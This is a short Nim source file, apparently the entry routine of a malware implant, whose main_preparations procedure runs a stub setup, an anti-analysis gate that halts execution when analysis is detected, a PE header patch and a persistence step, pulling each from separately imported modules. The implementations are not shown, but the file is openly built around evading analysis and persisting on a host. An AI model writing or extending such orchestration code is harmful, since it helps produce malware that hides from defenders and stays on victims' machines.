import ../../capabilities/patch
import ../winapi/stub
import evasion
import persist

proc main_preparations*(): void =
  # Runs the anti-analysis gate, stub setup, pe header patch and persistence
  stubMain()
  if not antiAnalysisGate():
    haltImmediately()
  patch_pe_headers()
  applyPersistence()
